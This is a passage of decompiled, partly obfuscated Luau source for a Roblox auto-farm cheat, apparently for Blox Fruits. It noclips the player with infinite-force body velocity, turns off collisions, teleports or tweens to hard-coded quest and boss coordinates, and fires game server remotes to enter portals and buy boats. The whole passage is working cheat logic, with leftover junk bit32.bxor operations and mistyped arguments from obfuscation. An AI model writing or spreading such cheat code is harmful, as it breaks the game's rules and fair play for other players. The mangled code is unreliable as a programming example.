														v21 = v45
														v49 = 1
														continue
													end
												elseif gate < v26[v21] then
													v51 = v27[v35]
													v26[v21] = gate
													v27[v21] = v51
												end

												v49 = 0
											end

											v31 += v32

											if v31 <= v28 then
												v29 = v41
												v57 = 1
											else
												v29 = v41
											end

											break
										end
									end

									if v57 == 1 then
										continue
									end

									break
								end
							end

							if magnitude - 1000 <= v29 then
								remote = nil
								v22 = nil
							end
						else
							remote = nil

							if v25 then
								set = {}
								v26 = {}
								v27 = {}

								for i, v57 in ipairs(v25) do
									v26[i] = (humanoidRootPart.Position - v57.gate.Position).Magnitude
									v27[i] = i
								end

								v28 = #v25
								v22 = nil
								v29 = 1e999
								v31 = 1

								if v31 <= v28 then
									v32 = 1

									while true do
										v33 = #v25
										v34 = 1
										v35 = nil
										v36 = 1

										if v36 <= v33 then
											v37 = 0
										else
											v37 = 1
										end

										local v54 = 0

										while true do
											if v37 == 0 then
												v38 = v36

												if not set[v38] then
													if v35 then
														if v26[v38] < v26[v35] then
															v35 = v38
														end
													else
														v35 = v38
													end
												end

												v36 += v34

												if v36 <= v33 then
													v37 = 0
												else
													v37 = 1
												end
											else
												set[v35] = true
												v39 = v25[v35]
												v40 = v25[v39.next]
												position2 = v40 and v40.gate.Position or v39.remote
												v41 = v26[v35] + (position - position2).Magnitude

												if v41 < v29 then
													v42 = v25[v27[v35]]
													remote = v42.remote
													v22 = v42.gate
													v43, v44, v45 = ipairs(v25)

													if type(v43) == "function" then
														v46 = v43
														v43 = v44
													else
														metatable = getmetatable(v43)
														v47 = type(metatable) == "table" and rawget(metatable, "__iter")

														if v47 then
															v46, v43, v45 = v47(v43)
														else
															v46 = next
															v45 = nil
														end
													end

													local v55 = 0

													while true do
														v45, v48 = v46(v43, v45)

														if v45 == nil then
															v55 = 1
															break
														end

														gate = v26[v35] + (position2 - v48.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															v55 = 2
															break
														end
													end

													if v55 == 1 then
														v36 = v31 + v32

														if not (v36 <= v28) then
															v29 = v41
															break
														end

														v33 = #v25
														v34 = 1
														v35 = nil
														v38 = 1

														if v38 <= v33 then
															v29 = v41
															v31 = v36
															v36 = v38

															if not set[v38] then
																if v35 then
																	if v26[v38] < v26[v35] then
																		v35 = v38
																	end
																else
																	v35 = v38
																end
															end

															v36 += v34

															if v36 <= v33 then
																v37 = 0
																continue
															end
														else
															v29 = v41
															v31 = v36
														end

														v37 = 1
														continue
													elseif v55 == 2 then
														while true do
															if v49 == 0 then
																v45, v50 = v46(v43, v45)

																if v45 == nil then
																	break
																end

																gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

																if set[v45] then
																	v21 = v45
																else
																	v21 = v45
																	v49 = 1
																	continue
																end
															elseif gate < v26[v21] then
																v51 = v27[v35]
																v26[v21] = gate
																v27[v21] = v51
															end

															v49 = 0
														end

														v31 += v32

														if v31 <= v28 then
															v29 = v41
															v54 = 1
														else
															v29 = v41
														end

														break
													end

													break
												end

												v43, v52, v45 = ipairs(v25)

												if type(v43) == "function" then
													v46 = v43
													v43 = v52
												else
													metatable2 = getmetatable(v43)
													v53 = type(metatable2) == "table" and rawget(metatable2, "__iter")

													if v53 then
														v46, v43, v45 = v53(v43)
													else
														v46 = next
														v45 = nil
													end
												end

												v41 = v29
												v49 = 0

												while true do
													if v49 == 0 then
														v45, v50 = v46(v43, v45)

														if v45 == nil then
															break
														end

														gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															continue
														end
													elseif gate < v26[v21] then
														v51 = v27[v35]
														v26[v21] = gate
														v27[v21] = v51
													end

													v49 = 0
												end

												v31 += v32

												if v31 <= v28 then
													v29 = v41
													v54 = 1
												else
													v29 = v41
												end

												break
											end
										end

										if v54 == 1 then
											continue
										end

										break
									end
								end

								if magnitude - 1000 <= v29 then
									remote = nil
									v22 = nil
								end
							else
								v22 = nil
							end
						end

						if remote then
							if typeof(v22) == "CFrame" and (humanoidRootPart.Position - v22.Position).Magnitude > 5 then
								usePortalTP = getgenv().UsePortalTP
								local getgenv_2 = getgenv()
								getgenv_2.UsePortalTP = false
								_tp(v22)
								local getgenv = getgenv()
								getgenv.UsePortalTP = usePortalTP
								return
							else
								v11 = true
								v136 = 1e999
								local v54 = v18

								if v54 and v54.PlaybackState == Enum.PlaybackState.Playing then
									v54:Pause()
								end

								v148()

								if not humanoidRootPart:FindFirstChild("BodyClip") then
									local bodyClip = Instance.new("BodyVelocity")
									Vector3.new(1e999, 1e999, 1e999)
									Vector3.new(0, 0, 0)
									bodyClip.Name = "BodyClip"
									bodyClip.Parent = humanoidRootPart
									bodyClip.MaxForce = Vector3.new(1e999, 1e999, 1e999)
									bodyClip.Velocity = Vector3.new(0, 0, 0)
								end

								local position3 = humanoidRootPart.Position
								pcall(function()
									replicated.Remotes.CommF_:InvokeServer("requestEntrance", remote)
								end)
								local count = 0
								local humanoidRootPart2

								repeat
									task.wait(0.5)
									count += 1
									character = plr.Character
									humanoidRootPart2 = character and character:FindFirstChild("HumanoidRootPart")
								until
									humanoidRootPart2 and (humanoidRootPart2.Position - position3).Magnitude > 150
									or count > 10

								if humanoidRootPart2 and (humanoidRootPart2.Position - position3).Magnitude > 150 then
									if v18 then
										v18:Cancel()
										v18 = nil
									end

									v148()
									part3.CFrame = humanoidRootPart2.CFrame
									v20 = Vector3.new(0, 0, 0)

									if type(instantSync) == "function" then
										pcall(instantSync)
									end

									local lastTime = tick()
									local v55 = humanoidRootPart2.Position
									local v56 = tick() + 2.5

									while humanoidRootPart2 and tick() < v56 and tick() - lastTime < 0.6 do
										task.wait(0.1)
										character = plr.Character
										humanoidRootPart2 = character and character:FindFirstChild("HumanoidRootPart")

										if
											humanoidRootPart2
											and v55
											and (humanoidRootPart2.Position - v55).Magnitude > 8
										then
											lastTime = tick()
										end

										if humanoidRootPart2 then
											v55 = humanoidRootPart2.Position
										else
											v55 = humanoidRootPart2
										end
									end

									if humanoidRootPart2 then
										part3.CFrame = humanoidRootPart2.CFrame
									end

									local getgenv = getgenv()
									getgenv.PortalCooldown = tick() + 2.5
								else
									local getgenv = getgenv()
									getgenv.PortalCooldown = tick() + 10

									if v54 and v18 == v54 and v54.PlaybackState == Enum.PlaybackState.Paused then
										v54:Play()
										v149(nil)
									end
								end

								v136 = tick()
								v11 = false
								return
							end
						end
					end

					local magnitude2 = (position - humanoidRootPart.Position).Magnitude
					local folder
					local vehicleSeat = character.Humanoid.SeatPart

					if p == "boat" and character.Humanoid.Sit and vehicleSeat and vehicleSeat:IsA("VehicleSeat") then
						while true do
							vehicleSeat = vehicleSeat.Parent

							if not vehicleSeat or vehicleSeat == workspace then
								break
							end

							if vehicleSeat.Parent == workspace:FindFirstChild("Boats") then
								folder = vehicleSeat
								break
							end
						end
					end

					if p == "boat" and not folder then
						return
					end

					local v25 = 328629255

					local function fn(position2, input, p2)
						if v11 then
							return
						end

						if
							v20
							and v18
							and (v18.PlaybackState == Enum.PlaybackState.Playing or v18.PlaybackState == Enum.PlaybackState.Delayed)
							and (input.Position - v20).Magnitude < 10
						then
							return
						end

						local boatSpeed = p2 and getgenv().BoatSpeed or getgenv().TweenSpeed
						v20 = input.Position

						if v18 then
							v18:Cancel()
						end

						if p2 then
							v147.TargetY = input.Position.Y
						end

						part3.Position = position2
						local vector3 = p2 and Vector3.new(input.Position.X, position2.Y, input.Position.Z)
							or input.Position
						local v26 = p2 and math.abs(input.Position.Y - position2.Y) / getgenv().BoatSpeed or 0
						local tw = TW
						local v27 = v25
						local tween = tw:Create(
							part3,
							TweenInfo.new(
								(vector3 - position2).Magnitude / boatSpeed,
								Enum.EasingStyle.Linear,
								Enum.EasingDirection.Out,
								0,
								false,
								v26
							),
							{ Position = vector3 }
						)
						v18 = tween
						local completed = tween.Completed

						local function fn2()
							if v18 ~= tween then
								return
							end

							v18 = nil
							v148()
						end

						bit32.bxor(v27, 418489186)
						completed:Connect(fn2)
						tween:Play()

						if v144 and v145 == (p2 and folder or nil) then
							return
						end

						local v28 = v149

						if not p2 then
							v28(nil)
							return
						end

						local v29 = folder

						if v29 then
							v28(v29)
						else
							v28(nil)
						end
					end

					if magnitude2 > 100 then
						local primaryPart = folder and folder.PrimaryPart
						v25 = 527465482

						if primaryPart then
							local primaryPart2 = folder.PrimaryPart

							for _, part in pairs(folder:GetDescendants()) do
								if part:IsA("BasePart") then
									part.CanCollide = false
								end
							end

							fn(primaryPart2.Position, CFrame.new(position) * primaryPart2.CFrame.Rotation, true)
						else
							local position2 = humanoidRootPart.Position

							if not character.Humanoid.Sit then
								fn(position2, cframe, 439958622)
								return
							end

							local cframe3 = CFrame.new(position.X, humanoidRootPart.Position.Y, position.Z)

							if cframe3 then
								fn(position2, cframe3, false)
							else
								fn(position2, cframe, false)
							end
						end
					else
						if v18 then
							v18:Cancel()
							v18 = nil
						end

						v148()

						if not folder then
							humanoidRootPart.CFrame = cframe
						elseif folder.PrimaryPart then
							folder.PrimaryPart.CFrame = cframe
						else
							humanoidRootPart.CFrame = cframe
						end
					end
				end
			elseif (humanoidRootPart.Position - v22.Position).Magnitude > 5 then
				usePortalTP = getgenv().UsePortalTP
				local getgenv_2 = getgenv()
				getgenv_2.UsePortalTP = false
				_tp(v22)
				local getgenv = getgenv()
				getgenv.UsePortalTP = usePortalTP
			else
				v11 = true

				if v18 then
					v18:Cancel()
					v18 = nil
				end

				v148()
				pcall(function()
					return replicated.Remotes.CommF_:InvokeServer("RaceV4Progress", "TeleportBack")
				end)
				task.wait(1)
				v11 = false
			end
		else
			if v18 then
				v18:Cancel()
				v18 = nil
			end

			v148()
			character.Humanoid.Sit = false
			character.Humanoid.Jump = true
			task.wait(0.1)

			if plr.Character ~= character then
				return
			end

			if not (character.Humanoid.Health > 0) then
				return
			end

			if not character.Humanoid.SeatPart then
				humanoidRootPart.CFrame *= CFrame.new(0, 10, 0)
			end
		end
	end

	function GetStableBoatHeight(p, p2, p3, value)
		local now = tick()

		if p3 then
			v147.DangerUntil = now + (value or 2.5)
		end

		return now < v147.DangerUntil and p2 or p
	end

	Players = RunSer
	v2 = v140
	v140 = bit32.bxor(v2, 258034612)
	Players.Heartbeat:Connect(function()
		local onFarm = shouldTween and true or false
		local getgenv = getgenv()
		getgenv.OnFarm = onFarm
		local character = plr.Character
		local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
		local now = tick()

		if not (now - v17 < 0.1) then
			v17 = now
			isFarming = v18 ~= nil or v144 or v11 or v135 == character and now - v137 < 2
			local soulReaper = workspace.Enemies:FindFirstChild("Soul Reaper")
			local humanoidRootPart2 = soulReaper and soulReaper:FindFirstChild("HumanoidRootPart")

			if
				_G.CDK_YM
				and QuestYama_3
				and humanoidRootPart
				and humanoidRootPart2
				and (humanoidRootPart.Position - humanoidRootPart2.Position).Magnitude <= 30
				and not workspace.Map:FindFirstChild("HellDimension")
			then
				isFarming = false
			end

			local humanoid = character and character:FindFirstChildOfClass("Humanoid")

			if humanoidRootPart and humanoid and not (humanoid.Health <= 0) then
				if isFarming then
					shouldTween = true
					local v21 = character.Humanoid.Sit and (_G.SailBoat_Hydra or _G.SailBoat_Tiki) and not v141()

					if v21 and humanoidRootPart:FindFirstChild("BodyClip") then
						humanoidRootPart.BodyClip:Destroy()
					elseif not (v21 or humanoidRootPart:FindFirstChild("BodyClip")) then
						local bodyClip = Instance.new("BodyVelocity")
						local vector3 = Vector3.new(1 / 0, 1 / 0, 1 / 0)
						bodyClip.Velocity = Vector3.new(0, 0, 0)
						bodyClip.MaxForce = vector3
						bodyClip.Parent = humanoidRootPart
						bodyClip.Name = "BodyClip"
					end

					if not character:FindFirstChild("highlight") then
						local highlight = Instance.new("Highlight", character)
						local color = Color3.fromRGB(0, 191, 255)
						highlight.OutlineColor = Color3.fromRGB(255, 255, 255)
						highlight.FillColor = color
						highlight.Name = "highlight"
						highlight.FillTransparency = 0.5
						highlight.OutlineTransparency = 0.2
					end

					for _, part in pairs(character:GetChildren()) do
						if part:IsA("BasePart") then
							part.CanCollide = false
						end
					end

					v16 = isFarming
				else
					shouldTween = false

					if v18 then
						v18:Cancel()
						v18 = nil
					end

					v20 = Vector3.new(0, 0, 0)
					v148()

					if isFarming ~= v16 then
						for _, part in pairs(character:GetChildren()) do
							if part:IsA("BasePart") then
								part.CanCollide = true
							end
						end
					end

					if humanoidRootPart:FindFirstChild("BodyClip") then
						humanoidRootPart.BodyClip:Destroy()
					end

					if character:FindFirstChild("highlight") then
						character.highlight:Destroy()
					end

					v16 = isFarming
				end
			end
		end
	end)

	function notween(cframe)
		if not plr.Character then
			return
		end

		if not plr.Character:FindFirstChild("HumanoidRootPart") then
			return
		end

		plr.Character.HumanoidRootPart.CFrame = cframe
	end

	function TryBuySelectedBoat(duration)
		local cframe = World3 and CFrame.new(-16927.451, 9.086, 433.864)
			or World2 and CFrame.new(-14.601969718933105, 10.590977668762207, 2953.75578125)

		if not cframe then
			return
		end

		_tp(cframe)
		local v21 = v15()

		if not v21 then
			return
		end

		if not ((cframe.Position - v21.Position).Magnitude <= 10) then
			return
		end

		if duration then
			task.wait(duration)
		end

		replicated.Remotes.CommF_:InvokeServer("BuyBoat", _G.SelectedBoat)
	end

	local function v21(): boolean
		local map = workspace:FindFirstChild("Map")

		if not map then
			return false
		end

		for _, childName in ipairs({ "TikiOutpost", "MysticIsland", "PrehistoricIsland" }) do
			local model = map:FindFirstChild(childName)

			if not model then
				continue
			end

			local position = model:IsA("Model") and model:GetPivot().Position or model.Position

			if plr:DistanceFromCharacter(position) <= 2000 then
				return true
			end
		end

		return false
	end

	function QuestB()
		local findBoss = _G.FindBoss
		bMon = findBoss

		if World1 then
			if findBoss == "The Gorilla King" then
				local cframe = CFrame.new(-1682.12, 50.07, 175.15)
				local cframe2 = CFrame.new(
					-1088.75977,
					8.13463783,
					-488.559906,
					-0.707134247,
					0,
					0.707079291,
					0,
					1,
					0,
					-0.707079291,
					0,
					-0.707134247
				)
				Qname = "JungleQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Chef" then
				local cframe = CFrame.new(-1151.81, 17.3, 3861.56)
				local cframe2 = CFrame.new(-1087.3760986328, 46.949409484863, 4040.1462402344)
				Qname = "BuggyQuest1"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "The Saw" then
				PosB = CFrame.new(-784.89715576172, 72.427383422852, 1603.5822753906)
			elseif findBoss == "Yeti" then
				local cframe = CFrame.new(1395.42, 78.03, -1305.22)
				local cframe2 = CFrame.new(1218.7956542969, 138.01184082031, -1488.0262451172)
				Qname = "SnowQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Mob Leader" then
				PosB = CFrame.new(-2844.7307128906, 7.4180502891541, 5356.6723632813)
			elseif findBoss == "Vice Admiral" then
				local cframe = CFrame.new(-4688.98, 5.88, 4226.45)
				local cframe2 = CFrame.new(-5006.5454101563, 88.032081604004, 2228819 / 512)
				Qname = "MarineQuest2"
				Qdata = 2
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Saber Expert" then
				PosB = CFrame.new(-1458.89502, 29.8870335, -50.633564)
			elseif findBoss == "Warden" then
				local cframe = CFrame.new(5318.15, 19.55, 862.04)
				local cframe2 = CFrame.new(
					5278.04932,
					2.15167475,
					944.101929,
					0.220546961,
					-4.49946401e-6,
					0.975376427,
					-0.0000195412576,
					1,
					9.03162072e-6,
					-0.975376427,
					-0.0000210519756,
					0.220546961
				)
				Qname = "ImpelQuest"
				Qdata = 1
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Chief Warden" then
				local cframe = CFrame.new(5318.15, 19.55, 862.04)
				local cframe2 = CFrame.new(
					5206.92578,
					0.997753382,
					814.976746,
					0.342041343,
					-0.00062915677,
					0.939684749,
					0.00191645394,
					0.999998152,
					-0.0000280422337,
					-0.939682961,
					0.00181045406,
					0.342041939
				)
				Qname = "ImpelQuest"
				Qdata = 2
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Swan" then
				local cframe = CFrame.new(5318.15, 19.55, 862.04)
				local cframe2 = CFrame.new(
					5325.09619,
					7.03906584,
					719.570679,
					-0.309060812,
					0,
					0.951042235,
					0,
					1,
					0,
					-0.951042235,
					0,
					-0.309060812
				)
				Qname = "ImpelQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Magma Admiral" then
				local cframe = CFrame.new(-5309.46, 18.47, 8487.28)
				local cframe2 = CFrame.new(-5765.8969726563, 82.92064666748, 8718.3046875)
				Qname = "MagmaQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Fishman Lord" then
				local cframe = CFrame.new(61401.22, 24.94, 1619.03)
				local cframe2 = CFrame.new(61260.15234375, 30.950881958008, 1193.4329833984)
				Qname = "FishmanQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Wysper" then
				local cframe = CFrame.new(-5953.06, 5469.16, 2086.32)
				local cframe2 = CFrame.new(-7866.1333007813, 5576.4311523438, -546.74816894531)
				Qname = "SkyExp1Quest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Thunder God" then
				local cframe = CFrame.new(-7032.42, 5591.9, 1358.31)
				local cframe2 = CFrame.new(-7994.984375, 2949645 / 512, -2088.6479492188)
				Qname = "SkyExp2Quest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Cyborg" then
				local cframe = CFrame.new(5256.22, 76.09, 4088.06)
				local cframe2 = CFrame.new(6094.0249023438, 73.770050048828, 3825.7348632813)
				Qname = "FountainQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Ice Admiral" then
				local cframe = CFrame.new(
					1266.08948,
					26.1757946,
					-1399.57678,
					-0.573599219,
					0,
					-0.81913656,
					0,
					1,
					0,
					0.81913656,
					0,
					-0.573599219
				)
				local cframe2 = CFrame.new(
					1266.08948,
					26.1757946,
					-1399.57678,
					-0.573599219,
					0,
					-0.81913656,
					0,
					1,
					0,
					0.81913656,
					0,
					-0.573599219
				)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			else
				if findBoss ~= "Greybeard" then
					return
				end

				local cframe = CFrame.new(-5081.3452148438, 85.221641540527, 4257.3588867188)
				local cframe2 = CFrame.new(-5081.3452148438, 85.221641540527, 4257.3588867188)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			end
		elseif World2 then
			if findBoss == "Diamond" then
				local cframe = CFrame.new(-427.5666809082, 73.313781738281, 1835.4208984375)
				local cframe2 = CFrame.new(-1576.7166748047, 198.59265136719, 13.724286079407)
				Qname = "Area1Quest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Jeremy" then
				local cframe = CFrame.new(636.79943847656, 73.413787841797, 918.00415039063)
				local cframe2 = CFrame.new(2006.9261474609, 448.95666503906, 853.98284912109)
				Qname = "Area2Quest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Orbitus" then
				local cframe = CFrame.new(-1250297 / 512, 73.359344482422, -3217.5324707031)
				local cframe2 = CFrame.new(-2172.7399902344, 103.32216644287, -2055693 / 512)
				Qname = "MarineQuest3"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Don Swan" then
				PosB = CFrame.new(2286.2004394531, 15.177839279175, 863.8388671875)
			elseif findBoss == "Smoke Admiral" then
				local cframe = CFrame.new(-5403.3720703125, 29.45538330078125, -5368.6787109375)
				local cframe2 = CFrame.new(-4846.11572265625, 234.29339599609375, -5590.91650390625)
				Qname = "IceSideQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Awakened Ice Admiral" then
				local cframe = CFrame.new(5668.9780273438, 28.519989013672, -6483.3520507813)
				local cframe2 = CFrame.new(6403.5439453125, 340.29766845703, -6894.5595703125)
				Qname = "FrostQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Tide Keeper" then
				local cframe = CFrame.new(-3053.9814453125, 237.18954467773, -10145.0390625)
				local cframe2 = CFrame.new(-3795.6423339844, 105.88877105713, -11421.307617188)
				Qname = "ForgottenQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Darkbeard" then
				local cframe = CFrame.new(941333 / 256, 62.751937866211, -3144.8332519531)
				local cframe2 = CFrame.new(941333 / 256, 62.751937866211, -3144.8332519531)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Cursed Captain" then
				local cframe = CFrame.new(916.928589, 181.092773, 33422)
				local cframe2 = CFrame.new(916.928589, 181.092773, 33422)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			else
				if findBoss ~= "Order" then
					return
				end

				local cframe = CFrame.new(-6217.2021484375, 28.047645568848, -5053.1357421875)
				local cframe2 = CFrame.new(-6217.2021484375, 28.047645568848, -5053.1357421875)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			end
		else
			if not World3 then
				return
			end

			if findBoss == "Stone" then
				local cframe = CFrame.new(-454.456696, 108.859253, 5951.14502)
				local cframe2 = CFrame.new(-1027.6512451172, 92.404174804688, 6578.8530273438)
				Qname = "PiratePortQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Hydra Leader" then
				local cframe = CFrame.new(2668043 / 512, 1004.35778859375, 758.1847534179688)
				local cframe2 = CFrame.new(5821.89794921875, 1019.0950927734375, -73.71923065185547)
				Qname = "VenomCrewQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Kilo Admiral" then
				local cframe = CFrame.new(2179.3010253906, 28.731239318848, -6739.9741210938)
				local cframe2 = CFrame.new(2764.2233886719, 432.46154785156, -7144.4580078125)
				Qname = "MarineTreeIsland"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Captain Elephant" then
				local cframe = CFrame.new(-13232.682617188, 332.40396118164, -7626.01171875)
				local cframe2 = CFrame.new(-13376.7578125, 433.28689575195, -4132553 / 512)
				Qname = "DeepForestIsland"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Beautiful Pirate" then
				local cframe = CFrame.new(-12682.096679688, 390.88653564453, -9902.1240234375)
				local cframe2 = CFrame.new(5283.609375, 22.56223487854, -110.78285217285)
				Qname = "DeepForestIsland2"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Cake Queen" then
				local cframe = CFrame.new(
					-819.376709,
					64.9259796,
					-10967.2832,
					-0.766061664,
					0,
					0.642767608,
					0,
					1,
					0,
					-0.642767608,
					0,
					-0.766061664
				)
				local cframe2 = CFrame.new(
					-678.648804,
					381.353943,
					-11114.2012,
					-0.908641815,
					0.00149294338,
					0.41757378,
					0.00837114919,
					0.999857843,
					0.0146408929,
					-0.417492568,
					0.0167988986,
					-0.90852499
				)
				Qname = "IceCreamIslandQuest"
				Qdata = 3
				PosQBoss = cframe
				PosB = cframe2
			elseif findBoss == "Longma" then
				local cframe = CFrame.new(-10238.875976563, 389.7912902832, -9549.7939453125)
				local cframe2 = CFrame.new(-10238.875976563, 389.7912902832, -9549.7939453125)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			else
				if findBoss ~= "Soul Reaper" then
					return
				end

				local cframe = CFrame.new(-9524.7890625, 315.80429077148, 6655.7192382813)
				local cframe2 = CFrame.new(-9524.7890625, 315.80429077148, 6655.7192382813)
				Qdata = nil
				PosQBoss = cframe
				PosB = cframe2
			end
		end
	end

	function QuestBeta()
		QuestB()
		return {
			[0] = _G.FindBoss,
			[1] = bMon,
			[2] = Qdata,
			[3] = Qname,
			[4] = PosB,
			[5] = PosQBoss,
		}
	end

	Players = require
	v2 = game:GetService("ReplicatedStorage")
	local v22 = Players(v2:WaitForChild("Quests"))
	local v23 = { "MarineQuest", "BartiloQuest", "CitizenQuest", "Trainees" }
	local v24 = {}
	v24.BanditQuest1 = CFrame.new(1049.91, 14.76, 1553.69)
	v24.JungleQuest = CFrame.new(-1682.12, 50.07, 175.15)
	v24.BuggyQuest1 = CFrame.new(-1151.81, 17.3, 3861.56)
	v24.DesertQuest = CFrame.new(869.77, 5.9, 4454.12)
	v24.SnowQuest = CFrame.new(1395.42, 78.03, -1305.22)
	v24.MarineQuest2 = CFrame.new(-4688.98, 5.88, 4226.45)
	v24.SkyQuest = CFrame.new(-4742.24, 967.4, -745.69)
	v24.PrisonerQuest = CFrame.new(5201.2, 19.55, 735.93)
	v24.ImpelQuest = CFrame.new(5318.15, 19.55, 862.04)
	v24.ColosseumQuest = CFrame.new(-1345.07, 12.48, -2916.7)
	v24.MagmaQuest = CFrame.new(-5309.46, 18.47, 8487.28)
	v24.FishmanQuest = CFrame.new(61401.22, 24.94, 1619.03)
	v24.SkyExp1Quest = CFrame.new(-4316.51, 1087.41, -557.15)
	v24.SkyExp2Quest = CFrame.new(-5953.78, 5469.44, 2092.76)
	v24.FountainQuest = CFrame.new(5256.22, 76.09, 4088.06)
	v24.Area1Quest = CFrame.new(-429.54, 71.77, 1836.18)
	v24.Area2Quest = CFrame.new(638.44, 71.77, 918.28)
	v24.MarineQuest3 = CFrame.new(-2440.8, 71.71, -3216.07)
	v24.ZombieQuest = CFrame.new(-5497.06, 47.59, -795.24)
	v24.SnowMountainQuest = CFrame.new(609.86, 400.12, -5372.26)
	v24.IceSideQuest = CFrame.new(-6064.07, 15.24, -4902.98)
	v24.FireSideQuest = CFrame.new(-5428.03, 15.06, -5299.43)
	v24.ShipQuest1 = CFrame.new(1037.8, 125.09, 32911.6)
	v24.ShipQuest2 = CFrame.new(968.81, 125.09, 33244.13)
	v24.FrostQuest = CFrame.new(5667.66, 26.8, -6486.09)
	v24.ForgottenQuest = CFrame.new(-3054.53, 239.96, -10144.42)
	v24.PiratePortQuest = CFrame.new(-449.16, 108.62, 5948)
	v24.DragonCrewQuest = CFrame.new(6737.78, 127.43, -713.23)
	v24.VenomCrewQuest = CFrame.new(5212.94, 1004.12, 755.67)
	v24.MarineTreeIsland = CFrame.new(2484.07, 74.28, -6786.64)
	v24.DeepForestIsland3 = CFrame.new(-10581.66, 330.87, -8761.19)
	v24.DeepForestIsland = CFrame.new(-13234.04, 331.49, -7625.4)
	v24.DeepForestIsland2 = CFrame.new(-12680.38, 389.97, -9902.02)
	v24.HauntedQuest1 = CFrame.new(-9479.22, 141.22, 5566.09)
	v24.HauntedQuest2 = CFrame.new(-9516.99, 172.02, 6078.47)
	v24.NutsIslandQuest = CFrame.new(-2104.39, 38.1, -10194.22)
	v24.IceCreamIslandQuest = CFrame.new(-820.65, 65.82, -10965.8)
	v24.CakeQuest1 = CFrame.new(-2021.32, 37.8, -12028.73)
	v24.CakeQuest2 = CFrame.new(-1927.92, 37.8, -12842.54)
	v24.ChocQuest1 = CFrame.new(233.23, 29.88, -12201.23)
	v24.ChocQuest2 = CFrame.new(150.51, 30.69, -12774.5)
	v24.CandyQuest1 = CFrame.new(-1167, 60, -14491)
	v24.TikiQuest1 = CFrame.new(-16547.75, 61.14, -173.41)
	v24.TikiQuest2 = CFrame.new(-16539.08, 55.69, 1051.57)
	v24.TikiQuest3 = CFrame.new(-16666.57, 105.29, 1576.69)
	v24.SubmergedQuest1 = CFrame.new(10778.88, -2087.72, 9265.18)
	v24.SubmergedQuest2 = CFrame.new(10880.69, -2086.2, 10032.62)
	v24.SubmergedQuest3 = CFrame.new(9640.09, -1992.45, 9613.65)

	function CheckSea(p): boolean
		local placeId = game.PlaceId

		if
			(placeId ~= 2753915549 and placeId ~= 85211729168715 or p ~= 1)
			and (placeId ~= 4442272183 and placeId ~= 79091703265657 or p ~= 2)
		then
			if placeId ~= 7449423635 and placeId ~= 100117331123089 then
				return false
			end

			if p ~= 3 then
				return false
			end
		end

		return true
	end

	local v25 = {}
	local v156 = 499152845

	local function v157(mob)
		if not mob then
			return nil
		end

		if mob ~= "" then
			local v26 = string.gsub(mob, "_", " ")

			if not v25[v26] then
				local workspace2 = workspace

				if v156 ~= 308983829 then
					local v27 = v156
					v156 = bit32.bxor(v27, 464925763)
				end

				local enemySpawns = workspace2:FindFirstChild("_WorldOrigin")
					and workspace._WorldOrigin:FindFirstChild("EnemySpawns")

				if enemySpawns then
					for _, child in pairs(enemySpawns:GetChildren()) do
						if string.find(string.lower(child.Name), string.lower(v26)) then
							v25[v26] = child.CFrame
							return v25[v26]
						elseif string.find(string.lower(child.Name), string.lower(mob)) then
							v25[v26] = child.CFrame
							return v25[v26]
						end
					end
				end

				local enemies = workspace:FindFirstChild("Enemies")

				if not enemies then
					return nil
				end

				for _, child in pairs(enemies:GetChildren()) do
					if
						string.find(string.lower(child.Name), string.lower(v26))
						and child:FindFirstChild("HumanoidRootPart")
					then
						v25[v26] = child.HumanoidRootPart.CFrame
						return v25[v26]
					end
				end

				return nil
			end

			return v25[v26]
		end

		return nil
	end

	function GetQuests()
		local value = plr.Data.Level.Value
		local v26 = {}

		if not (value >= 700 and CheckSea(1)) then
			if not (value >= 1500 and CheckSea(2)) then
				local v27 = -1

				for k, v28 in pairs(v22) do
					if table.find(v23, k) then
						continue
					end

					for k2, v29 in pairs(v28) do
						if not (v29.LevelReq <= value and v27 < v29.LevelReq) then
							continue
						end

						for k3, v30 in pairs(v29.Task) do
							if not (v30 > 1) then
								continue
							end

							v27 = v29.LevelReq
							v26 = { Mob = string.gsub(k3, "_", " "), NameQuest = k, ID = k2 }
						end
					end
				end
